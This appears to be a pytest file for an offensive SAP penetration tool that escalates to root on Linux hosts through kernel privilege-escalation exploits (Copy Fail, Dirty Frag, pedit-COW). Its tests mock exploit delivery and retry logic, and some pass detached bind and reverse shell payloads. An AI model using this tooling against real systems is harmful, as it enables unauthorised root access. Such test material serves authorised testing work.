    def _capture(msg):
        progress_msgs.append(msg)

    def _fake_egc(node, prog, params="", long_params=""):
        if prog == "python3" and params == "/tmp/.cf_s.py":
            return {"output": [], "success": True}
        if prog == "base64" and ".cf_result_" in params:
            import base64 as _b64
            return {"output": [_b64.b64encode(b"uid=0(root)\n").decode()],
                    "success": True}
        return {"output": [], "success": True}

    with patch("sapmap_exploit.execute_gw_command", side_effect=_fake_egc):
        out = run_as_root(n, "id", progress_cb=_capture)

    assert out["ok"] is True
    assert any("delivering exploit" in m for m in progress_msgs), (
        f"No 'delivering exploit' progress msg; got: {progress_msgs!r}")
    assert any("firing exploit" in m for m in progress_msgs), (
        f"No 'firing exploit' progress msg; got: {progress_msgs!r}")
    assert any("%)" in m and "chunk" in m for m in progress_msgs), (
        f"No '<n>%' chunk-progress msg; got: {progress_msgs!r}")


def test_copyfail_progress_cb_optional_default_none():
    """``progress_cb`` is optional - the OS Terminal `id` flow
    (which doesn't have a progress bar) calls run_as_root without
    a callback.  Lock the default-None signature."""
    from sapmap_copyfail import run_as_root
    import inspect
    sig = inspect.signature(run_as_root)
    assert "progress_cb" in sig.parameters
    assert sig.parameters["progress_cb"].default is None


def test_copyfail_progress_cb_buggy_callback_does_not_break_exploit():
    """A buggy/raising progress_cb must not propagate an exception
    that would tear down the exploit run."""
    from sapmap_copyfail import run_as_root

    n = _node()
    n.gw_vulnerable = True
    n.copyfail_kernel = "6.18.21"

    def _bad_cb(msg):
        raise RuntimeError("intentional test failure")

    def _fake_egc(node, prog, params="", long_params=""):
        if prog == "python3" and params == "/tmp/.cf_s.py":
            return {"output": [], "success": True}
        if prog == "base64" and ".cf_result_" in params:
            import base64 as _b64
            return {"output": [_b64.b64encode(b"uid=0(root)\n").decode()],
                    "success": True}
        return {"output": [], "success": True}

    with patch("sapmap_exploit.execute_gw_command", side_effect=_fake_egc):
        out = run_as_root(n, "id", progress_cb=_bad_cb)
    assert out["ok"] is True


def test_run_linux_lpe_forwards_progress_cb_to_copyfail():
    """run_linux_lpe must forward progress_cb to the chosen
    technique's run_as_root.  Without this, the shell_start
    handler's _set_progress wiring would be a no-op."""
    from sapmap_lpe_auto import run_linux_lpe
    cf_res = {"vulnerable": True, "kernel": "6.18.21", "reason": "ok"}
    df_res = {"vulnerable": False, "kernel": "6.18.21", "arch": "x86_64",
              "reason": "x", "mitigation_applied": False}

    captured_cb = {}
    def _fake_run_as_root(node, command, timeout=60.0, progress_cb=None):
        captured_cb["progress_cb"] = progress_cb
        return {"ok": True, "stdout": "uid=0", "error": ""}

    def _my_cb(msg):
        pass

    with patch("sapmap_copyfail.check_copyfail", return_value=cf_res), \
         patch("sapmap_dirtyfrag.check_dirtyfrag", return_value=df_res), \
         patch("sapmap_copyfail.run_as_root",
                 side_effect=_fake_run_as_root):
        out = run_linux_lpe(_node(), "id", progress_cb=_my_cb)

    assert out["ok"] is True
    assert captured_cb["progress_cb"] is _my_cb


def test_copyfail_retries_on_race_loss_and_succeeds():
    """The Copy Fail page-cache patch is race-based.  When the
    kernel evicts the patched pages between our patch loop and
    fork+execve, un-patched /usr/bin/su runs, asks for a real
    password, and dies with 'Authentication token manipulation
    error' - the wrapper script never runs, the result file
    stays missing.

    Operator-reported S4H regression: this race loses ~50% of the
    time on busy systems.  Before this fix, the FIRST race-loss
    meant the whole LPE attempt failed and the operator had to
    click Run again from the GUI.

    Auto-retry inside run_as_root re-fires `python3 SCRIPT` up to
    5 times; each invocation is an independent race attempt.  This
    test simulates the first 2 attempts losing the race + the 3rd
    landing the patch; the overall run must report ok=True.  Locks
    both the retry loop AND the early-break-on-success behaviour."""
    from sapmap_copyfail import run_as_root

    n = _node()
    n.gw_vulnerable = True
    n.copyfail_kernel = "6.18.21"

    # Mutable counter tracking which attempt we're on.  Each
    # `python3 SCRIPT` call increments it.  base64 read-back
    # returns "No such file" for attempts 1 + 2 (race lost),
    # then returns valid base64 of "uid=0(root)..." for attempt
    # 3 (race won).
    state = {"script_run_count": 0}

    def _fake_egc(node, prog, params="", long_params=""):
        if prog == "python3" and params == "/tmp/.cf_s.py":
            state["script_run_count"] += 1
            return {
                "output": ["Password: su: Authentication token "
                           "manipulation error"],
                "success": True,
            }
        # base64 read-back: file missing for first 2 script runs,
        # then has valid content on the 3rd.
        if prog == "base64" and ".cf_result_" in params:
            if state["script_run_count"] < 3:
                return {"output": [f"base64: {params}: No such "
                                    "file or directory"],
                        "success": False}
            # Race won on attempt 3 -> wrapper wrote
            # "uid=0(root)..." to the result file.  base64 of
            # "uid=0(root) gid=0(root)\n":
            import base64 as _b64
            content = b"uid=0(root) gid=0(root)\n"
            return {"output": [_b64.b64encode(content).decode()],
                    "success": True}
        # Sudo fallback shouldn't fire if base64 works for the
        # 3rd attempt, but be defensive.
        if prog == "sudo":
            return {"output": ["[sudo] password for ..."], "success": False}
        return {"output": [], "success": True}

    with patch("sapmap_exploit.execute_gw_command", side_effect=_fake_egc):
        out = run_as_root(n, "id")

    # 3 attempts fired before the success was detected.
    assert state["script_run_count"] == 3, (
        f"Expected exactly 3 SCRIPT runs (2 race-losses + 1 win); "
        f"got {state['script_run_count']}")
    # Overall run reports success with the won attempt's output.
    assert out["ok"] is True
    assert "uid=0(root)" in out["stdout"]


def test_copyfail_retry_loop_bails_after_max_attempts():
    """When EVERY attempt loses the race (very unusual), the
    retry loop must bail after the cap rather than hang forever.
    Lock the cap so a future regression doesn't accidentally
    bump it to unbounded.  Also verify the error string mentions
    `5 attempts` so the operator knows how hard the runner tried."""
    from sapmap_copyfail import run_as_root

    n = _node()
    n.gw_vulnerable = True
    n.copyfail_kernel = "6.18.21"

    state = {"script_run_count": 0}

    def _fake_egc(node, prog, params="", long_params=""):
        if prog == "python3" and params == "/tmp/.cf_s.py":
            state["script_run_count"] += 1
            return {
                "output": ["Password: su: Authentication token "
                           "manipulation error"],
                "success": True,
            }
        if prog == "base64" and ".cf_result_" in params:
            return {"output": ["No such file or directory"],
                    "success": False}
        if prog == "sudo":
            return {"output": [], "success": False}
        return {"output": [], "success": True}

    with patch("sapmap_exploit.execute_gw_command", side_effect=_fake_egc):
        out = run_as_root(n, "id")

    # All 5 retry attempts fired before the loop bailed.
    assert state["script_run_count"] == 5, (
        f"Retry loop should attempt exactly 5 times; got "
        f"{state['script_run_count']}")
    assert out["ok"] is False
    assert "5 attempts" in out["error"], (
        f"Error must mention attempt count so operator knows the "
        f"runner already retried: {out['error']!r}")


def test_copyfail_deterministic_failure_diagnosis():
    """When ALL 5 attempts hit the SAME PAM failure, the exploit
    primitive is being silently rejected - the kernel is patched
    even though our heuristic vuln-check says otherwise.  More
    retries won't help that case.  Operator-actionable: the
    diagnostic must say 'deterministic' and recommend a
    different LPE path, NOT 'race lost, retry'.

    Regression for S4H lab: SLES 6.4 kernel reports vulnerable
    via authencesn cipher heuristic, but every exploit attempt
    deterministically returns 'Authentication token manipulation
    error'.  Previously we surfaced 'race lost - retry usually
    works', which sent the operator into pointless retry loops.
    """
    from sapmap_copyfail import run_as_root

    n = _node()
    n.gw_vulnerable = True
    n.copyfail_kernel = "6.4.0-150700.53.52-default"

    def _fake_egc(node, prog, params="", long_params=""):
        # Every attempt: same PAM error, no result file.
        if prog == "python3" and params == "/tmp/.cf_s.py":
            return {
                "output": ["Password: su: Authentication token "
                           "manipulation error"],
                "success": True,
            }
        if prog == "base64" and ".cf_result_" in params:
            return {"output": ["No such file or directory"],
                    "success": False}
        if prog == "sudo":
            return {"output": [], "success": False}
        return {"output": [], "success": True}

    with patch("sapmap_exploit.execute_gw_command", side_effect=_fake_egc):
        out = run_as_root(n, "id")

    assert out["ok"] is False
    # Diagnostic must say DETERMINISTIC (uppercase in the message
    # so the operator can't miss it) and explain that retries are
    # useless on this kernel.
    err_low = out["error"].lower()
    assert "deterministic" in err_low, (
        f"All-same-error must produce 'deterministic' diagnostic; "
        f"got: {out['error']!r}")
    # And it should mention silent vendor backport as the likely
    # cause - operator-actionable.
    assert ("silent" in err_low or "backport" in err_low), (
        f"Diagnostic must mention silent/backport as the likely "
        f"cause; got: {out['error']!r}")


def test_copyfail_intermittent_failure_diagnosis():
    """When attempts produce MIXED errors (some PAM auth fail,
    some different), the exploit primitive IS working but the
    race is hard to win - retrying the whole 5-attempt cycle
    might succeed.  Diagnostic must say 'race-based, retry',
    NOT 'deterministic, give up'."""
    from sapmap_copyfail import run_as_root

    n = _node()
    n.gw_vulnerable = True
    n.copyfail_kernel = "6.18.21"

    state = {"call_count": 0}
    def _fake_egc(node, prog, params="", long_params=""):
        if prog == "python3" and params == "/tmp/.cf_s.py":
            state["call_count"] += 1
            # Mix the outputs so the all-same heuristic doesn't fire.
            # Attempts 1, 3, 5: PAM error.
            # Attempts 2, 4: weird unrelated error.
            if state["call_count"] in (1, 3, 5):
                return {
                    "output": ["Password: su: Authentication token "
                               "manipulation error"],
                    "success": True,
                }
            return {"output": ["something else happened"],
                    "success": True}
        if prog == "base64" and ".cf_result_" in params:
            return {"output": ["No such file or directory"],
                    "success": False}
        if prog == "sudo":
            return {"output": [], "success": False}
        return {"output": [], "success": True}

    with patch("sapmap_exploit.execute_gw_command", side_effect=_fake_egc):
        out = run_as_root(n, "id")

    assert out["ok"] is False
    err_low = out["error"].lower()
    # Mixed outcomes -> race-based, not deterministic.  The error
    # must NOT call this deterministic (would be a misdiagnosis).
    assert "deterministic" not in err_low, (
        f"Mixed-outcome attempts must NOT be diagnosed as "
        f"deterministic; got: {out['error']!r}")


def test_copyfail_empty_result_file_reported_as_success_for_detached_payloads():
    """CRITICAL: when the operator command is a detached shell
    payload (e.g. `(nohup python3 -c '<bind_shell>' &)`), the
    wrapper script produces ZERO stdout (everything redirected
    to /dev/null + backgrounded).  The result file IS created
    by the wrapper's `>` redirect but it's EMPTY.

    `_read_b64` must return ``b""`` (empty bytes - legitimate
    success signal) for an empty file, NOT None (which would
    indicate "exploit failed").

    Operator-reported S4D regression: bind-shell deployment via
    linuxlpe_root lost 5/5 race attempts according to SAPMAP -
    but the exploit had actually succeeded every time, listener
    was open on the target.  Root cause: the OLD condition
    `not ok or not out or "No such file" in out` treated
    ok=True/out="" as "base64 returned nothing, fall back to
    sudo", sudo wasn't NOPASSWD-configured, sudo error text got
    caught by err_markers, returned None.

    Fix: distinguish "base64 succeeded with empty output (file
    exists, is empty)" from "base64 failed or file missing".
    Empty + ok=True -> return b"".  Empty + ok=False -> None."""
    from sapmap_copyfail import run_as_root

    n = _node()
    n.gw_vulnerable = True
    n.copyfail_kernel = "6.18.21"

    def _fake_egc(node, prog, params="", long_params=""):
        # Exploit script runs cleanly (no stdout from the
        # detached payload).
        if prog == "python3" and params == "/tmp/.cf_s.py":
            return {"output": [], "success": True}
        # base64 of the unique RESULT path - file EXISTS but
        # is EMPTY (the detached payload produced no stdout).
        # SAPXPG returns empty output, success=True.
        if prog == "base64" and ".cf_result_" in params:
            return {"output": [], "success": True}
        # sudo MUST NOT be called when the first base64 already
        # succeeded.  If this branch fires, the fix is broken.
        if prog == "sudo":
            raise AssertionError(
                "sudo fallback fired for an empty-but-successful "
                "base64 call; the empty-file regression has "
                "returned")
        return {"output": [], "success": True}

    with patch("sapmap_exploit.execute_gw_command", side_effect=_fake_egc):
        out = run_as_root(n, "(nohup python3 -c '...' &)")

    # Exploit succeeded with empty result (detached payload).
    # Must report ok=True, NOT race-lost.
    assert out["ok"] is True, (
        f"Empty result file must be reported as success for "
        f"detached payloads (bind/reverse shell); got: {out!r}")
    # stdout is the empty bytes decoded to string.
    assert out["stdout"] == "", (
        f"Empty result -> empty stdout; got: {out['stdout']!r}")


def test_copyfail_missing_result_file_still_reported_as_failure():
    """The empty-file fix must not break the actual race-lost
    detection.  When the file is MISSING (not just empty), the
    exploit truly failed and we must still report ok=False.

    Distinguishing characteristic: SAPXPG returns success=False
    (or success=True with "No such file" in output, depending
    on the kernel's base64 behavior) for a missing file, vs
    success=True with empty output for an empty file."""
    from sapmap_copyfail import run_as_root

    n = _node()
    n.gw_vulnerable = True
    n.copyfail_kernel = "6.18.21"

    def _fake_egc(node, prog, params="", long_params=""):
        if prog == "python3" and params == "/tmp/.cf_s.py":
            return {"output": ["Password: su: Authentication token "
                                "manipulation error"], "success": True}
        # base64 of missing file - returns "No such file"
        # error message, success=False.
        if prog == "base64" and ".cf_result_" in params:
            return {"output": [f"base64: {params}: No such file"],
                    "success": False}
        # sudo also fails (file genuinely missing)
        if prog == "sudo" and "base64" in params:
            return {"output": ["[sudo] password for s4dadm:"],
                    "success": False}
        return {"output": [], "success": True}

    with patch("sapmap_exploit.execute_gw_command", side_effect=_fake_egc):
        out = run_as_root(n, "id")

    # Missing file -> race lost (real failure).
    assert out["ok"] is False
    assert "missing after exploit" in out["error"]


def test_copyfail_rejects_sudo_error_text_as_b64():
    """Regression for the S4H 'garbled root output' bug.  When the
    exploit lost the race + the unique RESULT path didn't exist,
    the read-back path was:

      1. `base64 /tmp/.cf_result_<id>` -> stderr 'No such file...'
         (success=False, output captured may include error msg)
      2. fallback: `sudo base64 /tmp/.cf_result_<id>` -> sudo isn't
         NOPASSWD on this SAP user, so sudo prints e.g.
         '[sudo] password for s4hadm:' or
         'sudo: a password is required' to stderr.
      3. The old guard only checked for 'No such file' substring -
         missed the sudo error markers - let the text through.
      4. _b64.b64decode treats the sudo error as base64-encoded
         data -> garbage bytes -> surfaces as the operator's
         'root command output' in the GUI.

    With the hardened guard, _read_b64 must return None in step 2,
    making the runner correctly report failure instead."""
    from sapmap_copyfail import run_as_root

    n = _node()
    n.gw_vulnerable = True
    n.copyfail_kernel = "6.18.21"

    def _fake_egc(node, prog, params="", long_params=""):
        # Exploit script runs - simulate the race-lost exploit_out.
        if prog == "python3" and params == "/tmp/.cf_s.py":
            return {
                "output": ["Password: su: Authentication token "
                            "manipulation error"],
                "success": True,
            }
        # base64 of the unique RESULT path - file doesn't exist.
        if prog == "base64" and ".cf_result_" in params:
            return {
                "output": [f"base64: {params}: No such file or directory"],
                "success": False,
            }
        # sudo fallback - returns the sudo error text the old guard
        # would have mistakenly b64decoded.
        if prog == "sudo" and "base64" in params and ".cf_result_" in params:
            return {
                "output": ["[sudo] password for s4hadm: ",
                          "sudo: a password is required"],
                "success": False,
            }
        return {"output": [], "success": True}

    with patch("sapmap_exploit.execute_gw_command", side_effect=_fake_egc):
        out = run_as_root(n, "id")

    # With the hardened guard, _read_b64 returns None -> ok=False -
    # NOT a fake-success uid=0(root) reading garbage from the sudo
    # error text.
    assert out["ok"] is False, (
        f"Race-lost exploit + sudo-fallback error must surface as "
        f"failure, not as a garbled-bytes 'success'.  got: {out!r}")
    assert "missing after exploit" in out["error"]
    # The actual stdout returned to the caller MUST NOT contain
    # garbage bytes from the b64-decoded sudo error.
    assert not out["stdout"], (
        f"stdout must be empty when the file is missing; got "
        f"{out['stdout']!r}")


def test_copyfail_rejects_random_non_b64_text():
    """Belt and braces: even if the marker list is incomplete, the
    strict base64-alphabet check must catch anything that isn't
    valid base64.  Simulates a fallback returning text with chars
    outside [A-Za-z0-9+/=]."""
    from sapmap_copyfail import run_as_root

    n = _node()
    n.gw_vulnerable = True
    n.copyfail_kernel = "6.18.21"

    def _fake_egc(node, prog, params="", long_params=""):
        if prog == "python3" and params == "/tmp/.cf_s.py":
            return {"output": ["exploit failed silently"], "success": True}
        if prog == "base64" and ".cf_result_" in params:
            # Some weird error containing spaces, dashes, colons -
            # all chars NOT in base64 alphabet, but NOT in our
            # error-marker list either.  Strict-alphabet check
            # must catch this.
            return {
                "output": ["base64: unknown option -- ?",
                          "Try 'base64 --help' for more information."],
                "success": False,
            }
        if prog == "sudo":
            return {"output": ["random-unrecognized-error"], "success": False}
        return {"output": [], "success": True}

    with patch("sapmap_exploit.execute_gw_command", side_effect=_fake_egc):
        out = run_as_root(n, "id")

    assert out["ok"] is False
    assert not out["stdout"]


# test_copyfail_surfaces_auth_token_failure_marker (deleted):
# The original test asserted "race lost" in the failure error,
# but the 5-attempt retry loop + deterministic-vs-intermittent
# diagnostic distinction (added in the S4H follow-up) re-classify
# the "all 5 attempts hit the same PAM error" case as
# DETERMINISTIC, not race-lost.  Coverage is preserved by:
#   * test_copyfail_deterministic_failure_diagnosis (above) -
#     locks the deterministic-fail message path
#   * test_copyfail_intermittent_failure_diagnosis (above) -
#     locks the race-lost-retry message path
# The old single-attempt "race lost" wording is no longer used.


def test_dirtyfrag_uses_unique_result_path_per_run():
    """Mirror of the copyfail fix.  Same sticky-bit issue, same
    unique-RESULT-path solution.  Dirty Frag's binary blob has
    /tmp/.df_run.sh hardcoded at offset 0xa1 so WRAPPER stays
    shared, but the RESULT path is free to vary per run."""
    from sapmap_dirtyfrag import run_as_root

    n = _node()
    n.gw_vulnerable = True
    n.dirtyfrag_kernel = "6.18.21"

    gw_calls = []
    def _fake_egc(node, prog, params="", long_params=""):
        gw_calls.append((prog, params, long_params[:200] if long_params else ""))
        if prog in ("base64", "sudo") and ".df_result" in params:
            return {"output": ["No such file or directory"], "success": False}
        return {"output": [], "success": True}

    with patch("sapmap_dirtyfrag._load_blob", return_value={
            "hex": "00" * 100, "size": 100, "sha256": "a" * 64}), \
         patch("sapmap_exploit.execute_gw_command", side_effect=_fake_egc):
        out1 = run_as_root(n, "id")
        out2 = run_as_root(n, "whoami")

    result_paths = set()
    for (prog, params, lp) in gw_calls:
        import re as _re
        for haystack in (params, lp):
            for m in _re.finditer(r"/tmp/\.df_result_[0-9a-f]+", haystack):
                result_paths.add(m.group())

    assert len(result_paths) >= 2, (
        f"Each Dirty Frag run must use a UNIQUE "
        f"/tmp/.df_result_<id> path; found only "
        f"{result_paths!r} across 2 runs.")
    bare = {p for p in result_paths if p == "/tmp/.df_result"}
    assert not bare, (
        f"Found shared /tmp/.df_result path in use - regression: "
        f"{result_paths!r}")


def test_cf_exploit_script_wrapper_writes_command_verbatim():
    """When the generated exploit script runs, it must write the
    EXACT operator command (after our `> /tmp/.cf_result 2>&1`
    redirect) to the wrapper script — no mutation, no double-
    escaping.  Simulate the _wf.write call to verify."""
    payload = "echo 'hello world' && id"
    script = _build_cf_exploit_script(payload)
    # The script has two _wf.write calls — the first writes the
    # `#!/bin/sh\n` shebang, the second writes the operator command.
    # Recover both literals and verify the command line.
    import re
    matches = re.findall(r"_wf\.write\((.+?)\)\n", script)
    assert len(matches) >= 2, (
        f"Expected at least two _wf.write calls; got {len(matches)}")
    shebang_literal = eval(matches[0])
    cmd_literal = eval(matches[1])
    assert shebang_literal == "#!/bin/sh\n"
    # The wrapper script's command line must end with the redirect
    # we appended.
    assert cmd_literal.endswith(" > /tmp/.cf_result 2>&1\n")
    # And the operator's original command must be present verbatim
    # (before the redirect).
    assert payload in cmd_literal


# ===========================================================================
# OS Terminal + Reverse/Bind Shell re-routing through Linux LPE for root
# ===========================================================================
# When the operator picks method="linuxlpe_root" in the OS Command
# Terminal or Reverse/Bind Shell modal, the backend routes the
# command / payload through sapmap_lpe_auto.run_linux_lpe() and adapts
# the {ok, stdout, method, error} return shape to the
# {success, output, error} shape the rest of exec_command /
# shell_start expect.  Mirror of the Windows winlpe_system wiring
# (test_windows_lpe.py:test_run_windows_lpe_result_shape_*).


def test_run_linux_lpe_result_shape_matches_exec_command_adapter():
    """Lock the four-field shape so the OS Terminal's linuxlpe_root
    branch doesn't silently drop a key if run_linux_lpe gains new
    fields later.  Same pattern as the Windows side."""
    from sapmap_lpe_auto import run_linux_lpe
    cf_res = {"vulnerable": True, "kernel": "6.18.21", "reason": "ok"}
    df_res = {"vulnerable": False, "kernel": "6.18.21", "arch": "x86_64",
              "reason": "x", "mitigation_applied": False}

    with patch("sapmap_copyfail.check_copyfail", return_value=cf_res), \
         patch("sapmap_dirtyfrag.check_dirtyfrag", return_value=df_res), \
         patch("sapmap_copyfail.run_as_root", return_value={
            "ok": True,
            "stdout": "uid=0(root)\nLine2\nLine3",
            "error": ""}):
        lpe_res = run_linux_lpe(_node(), "id")

    adapted = {
        "success": bool(lpe_res.get("ok")),
        "output": (lpe_res.get("stdout") or "").splitlines(),
        "error": lpe_res.get("error", ""),
        "linuxlpe_method": lpe_res.get("method", ""),
    }
    assert adapted["success"] is True
    assert adapted["output"] == ["uid=0(root)", "Line2", "Line3"]
    assert adapted["error"] == ""
    assert adapted["linuxlpe_method"] == "copyfail"


def test_run_linux_lpe_failure_adapter_preserves_error():
    """When neither Copy Fail nor Dirty Frag is viable, the adapter
    must surface the picker's explanatory error verbatim so the
    operator sees a clear reason in the OS terminal / shell modal."""
    from sapmap_lpe_auto import run_linux_lpe
    cf_res = {"vulnerable": False, "kernel": "6.19.12",
              "reason": "patched kernel 6.19.12 — Copy Fail blocked"}
    df_res = {"vulnerable": False, "kernel": "6.19.12", "arch": "x86_64",
              "reason": "modprobe blacklist applied — Dirty Frag blocked",
              "mitigation_applied": True}

    with patch("sapmap_copyfail.check_copyfail", return_value=cf_res), \
         patch("sapmap_dirtyfrag.check_dirtyfrag", return_value=df_res):
        lpe_res = run_linux_lpe(_node(), "id")

    adapted = {
        "success": bool(lpe_res.get("ok")),
        "output": (lpe_res.get("stdout") or "").splitlines(),
        "error": lpe_res.get("error", ""),
        "linuxlpe_method": lpe_res.get("method", ""),
    }
    assert adapted["success"] is False
    # The picker's mitigation-aware summary should be preserved
    # (so the operator sees "both LPE techniques blocked - ...").
    assert ("Dirty Frag" in adapted["error"]
            or "LPE" in adapted["error"])
    assert adapted["linuxlpe_method"] == ""


def test_run_linux_lpe_accepts_fire_and_forget_kwarg():
    """run_linux_lpe must accept the fire_and_forget kwarg for API
    symmetry with sapmap_winlpe_auto.run_windows_lpe.  Currently a
    no-op at the runner level (copyfail/dirtyfrag's subshell-redirect
    wrapper handles detached payloads naturally), but the parameter
    must exist so the shell_start handler can pass it uniformly
    without an OS-specific branch."""
    from sapmap_lpe_auto import run_linux_lpe
    cf_res = {"vulnerable": True, "kernel": "6.18.21", "reason": "ok"}
    df_res = {"vulnerable": False, "kernel": "6.18.21", "arch": "x86_64",
              "reason": "x", "mitigation_applied": False}

    with patch("sapmap_copyfail.check_copyfail", return_value=cf_res), \
         patch("sapmap_dirtyfrag.check_dirtyfrag", return_value=df_res), \
         patch("sapmap_copyfail.run_as_root", return_value={
            "ok": True, "stdout": "", "error": ""}):
        # Must not raise TypeError about unknown kwarg
        out = run_linux_lpe(_node(),
                              "(nohup python3 -c '...' "
                              "</dev/null >/dev/null 2>&1 &)",
                              fire_and_forget=True)
    assert out["ok"] is True
    assert out["method"] == "copyfail"


# ===========================================================================
# root dropdown — Linux mirror of the SYSTEM dropdown
# ===========================================================================
# When the operator opens the OS Command Terminal or Reverse/Bind
# Shell modal on a Linux host with a viable LPE technique, the
# method dropdown must offer "🔥 root (via Linux LPE)" gated on
# copyfail_vulnerable || dirtyfrag_vulnerable.  Mirror of the
# Windows tests in test_windows_lpe.py:test_system_badge_*.


def test_root_dropdown_references_copyfail_dirtyfrag_vulnerable_flags():
    """The dropdown gating JS must read BOTH copyfail_vulnerable and
    dirtyfrag_vulnerable so a renamed model field doesn't silently
    leave the option permanently disabled.  Lock both names here."""
    import sapmap_html
    html = sapmap_html.get_html()
    assert "n.copyfail_vulnerable" in html, (
        "Copy Fail vuln flag missing from root-dropdown gating")
    assert "n.dirtyfrag_vulnerable" in html, (
        "Dirty Frag vuln flag missing from root-dropdown gating")


def test_root_dropdown_includes_linuxlpe_root_option():
    """Both the OS Terminal modal and the Reverse/Bind Shell modal
    must offer the linuxlpe_root method value with a recognisable
    label so the operator can pick it.  Static-option + addS/addT
    label both checked."""
    import sapmap_html
    html = sapmap_html.get_html()
    assert "'linuxlpe_root'" in html, (
        "linuxlpe_root method value missing from JS dropdown builder")
    assert "root (via Linux LPE)" in html, (
        "root-via-Linux-LPE label missing from dropdown")
    # The OS Terminal modal also has a static <option> fallback
    # (in case the JS rebuild doesn't fire) - lock the value there.
    assert 'value="linuxlpe_root"' in html, (
        "linuxlpe_root static <option> missing from OS Terminal modal")


def test_root_dropdown_default_select_prefers_linuxlpe_when_available():
    """When a Linux host has a viable LPE technique AND no Windows
    LPE (mutually exclusive in practice), the method dropdown must
    default-select linuxlpe_root so the operator doesn't have to
    drop down and pick it manually - same UX as winlpe_system on
    Windows hosts."""
    import sapmap_html
    html = sapmap_html.get_html()
    # The default-select ternary chain reads:
    #   hasWinLpe   -> 'winlpe_system'
    #   hasLinuxLpe -> 'linuxlpe_root'
    #   hasCve      -> 'cve_31324'
    #   ...
    # Lock the Linux LPE branch existing in BOTH the OS Terminal
    # (hasLinuxLpe) AND Shell modal (hasLinuxLpeS) ternaries.
    assert "hasLinuxLpe" in html, (
        "Linux LPE auto-select branch missing from OS Terminal ternary")
    assert "hasLinuxLpeS" in html, (
        "Linux LPE auto-select branch missing from Shell modal ternary")


# ===========================================================================
# pedit-COW prereq probe (CVE-2026-46331)
# ===========================================================================

def test_peditcow_windows_short_circuits():
    """Windows hosts must early-exit with reason set, no SAPXPG calls."""
    from sapmap_peditcow import check_peditcow
    with patch("sapmap_exploit.execute_gw_command") as gw:
        out = check_peditcow(_node(os_type="Windows Server 2019"))
    assert out["vulnerable"] is False
    assert "Windows" in out["reason"]
    gw.assert_not_called()


def test_peditcow_non_x86_arch_fails():
    """ARM64 / aarch64 hosts can't run the vendored x86_64 blob."""
    from sapmap_peditcow import check_peditcow
    fake = _exec_gw_canned({
        ("uname", "-r"): ["6.4.0-150600-default"],
        ("uname", "-m"): ["aarch64"],
    })
    with patch("sapmap_exploit.execute_gw_command", side_effect=fake):
        out = check_peditcow(_node())
    assert out["vulnerable"] is False
    assert "x86_64" in out["reason"]


def test_peditcow_kernel_below_window_rejected():
    """RHEL 7 / CentOS 7 (3.10) is below the 5.18 floor — must reject."""
    from sapmap_peditcow import check_peditcow
    fake = _exec_gw_canned({
        ("uname", "-r"): ["3.10.0-1160.el7.x86_64"],
        ("uname", "-m"): ["x86_64"],
    })
    with patch("sapmap_exploit.execute_gw_command", side_effect=fake):
        out = check_peditcow(_node())
    assert out["vulnerable"] is False
    assert out["kernel_in_window"] is False
    assert "outside the pedit-COW window" in out["reason"]


def test_peditcow_kernel_above_window_rejected():
    """v7.1-rc7+ has the upstream fix — must reject."""
    from sapmap_peditcow import check_peditcow
    fake = _exec_gw_canned({
        ("uname", "-r"): ["7.2.0-fresh"],
        ("uname", "-m"): ["x86_64"],
    })
    with patch("sapmap_exploit.execute_gw_command", side_effect=fake):
        out = check_peditcow(_node())
    assert out["vulnerable"] is False
    assert out["kernel_in_window"] is False


def test_peditcow_userns_disabled_short_circuits():
    """When max_user_namespaces=0 (hardened host) — exploit can't get
    CAP_NET_ADMIN, must report not-viable with the reason."""
    from sapmap_peditcow import check_peditcow
    # SLES 15 SP6 ships 6.4 which IS in the 5.18-7.1 window — picks
    # up the upstream-backported bug.  Using 5.14 would short-circuit
    # at the kernel-window check before reaching the userns probe.
    fake = _exec_gw_canned({
        ("uname", "-r"): ["6.4.0-150600.21-default"],
        ("uname", "-m"): ["x86_64"],
        ("ls",    "/etc/modprobe.d/"): [""],
        ("cat",   "/proc/sys/user/max_user_namespaces"): ["0"],
        ("cat",   "/proc/sys/kernel/unprivileged_userns_clone"): [""],
    })
    with patch("sapmap_exploit.execute_gw_command", side_effect=fake):
        out = check_peditcow(_node())
    assert out["vulnerable"] is False
    assert out["userns_ok"] is False
    assert "user namespaces disabled" in out["reason"]


def test_peditcow_unshare_blocked_by_apparmor():
    """sysctls allow but unshare(-U) is denied by AppArmor — must
    report not-viable with the policy-denial reason."""
    from sapmap_peditcow import check_peditcow
    fake = _exec_gw_canned({
        ("uname", "-r"): ["6.4.0-150600-default"],
        ("uname", "-m"): ["x86_64"],
        ("ls",    "/etc/modprobe.d/"): [""],
        ("cat",   "/proc/sys/user/max_user_namespaces"): ["28633"],
        ("cat",   "/proc/sys/kernel/unprivileged_userns_clone"): [""],
        ("unshare", None): ["unshare: namespace creation failed"],
    })
    with patch("sapmap_exploit.execute_gw_command", side_effect=fake):
        out = check_peditcow(_node())
    assert out["vulnerable"] is False
    assert out["userns_ok"] is False
    assert "AppArmor" in out["reason"] or "policy" in out["reason"]


def test_peditcow_modprobe_blacklist_short_circuits():
    """Operator-applied /etc/modprobe.d/disable-act_pedit.conf mitigation
    must be detected and reported before bothering with userns checks."""
    from sapmap_peditcow import check_peditcow
    fake = _exec_gw_canned({
        ("uname", "-r"): ["6.4.0-150600.21-default"],
        ("uname", "-m"): ["x86_64"],
        ("ls",    "/etc/modprobe.d/"): ["disable-act_pedit.conf"],
        ("cat",   "/etc/modprobe.d/disable-act_pedit.conf"): [
            "blacklist act_pedit",
        ],
    })
    with patch("sapmap_exploit.execute_gw_command", side_effect=fake):
        out = check_peditcow(_node())
    assert out["vulnerable"] is False
    assert out["mitigation_applied"] is True
    assert "blacklist" in out["reason"].lower() or "mitigation" in out["reason"].lower()


def test_peditcow_blob_missing_makes_vulnerable_false():
    """When everything else aligns but the vendored binary isn't built
    yet, must report not-vulnerable + tell operator about build.sh."""
    from sapmap_peditcow import check_peditcow
    fake = _exec_gw_canned({
        ("uname", "-r"): ["6.4.0-150600-default"],
        ("uname", "-m"): ["x86_64"],
        ("ls",    "/etc/modprobe.d/"): [""],
        ("cat",   "/proc/sys/user/max_user_namespaces"): ["28633"],
        ("cat",   "/proc/sys/kernel/unprivileged_userns_clone"): [""],
        ("unshare", None): ["PC_NS_OK_42"],
    })
    with patch("sapmap_exploit.execute_gw_command", side_effect=fake), \
         patch("sapmap_peditcow._load_blob", return_value=None):
        out = check_peditcow(_node())
    assert out["vulnerable"] is False
    assert out["blob_available"] is False
    assert "build.sh" in out["reason"]


def test_peditcow_full_viability_with_blob():
    """All boxes ticked — vulnerable=True."""
    from sapmap_peditcow import check_peditcow
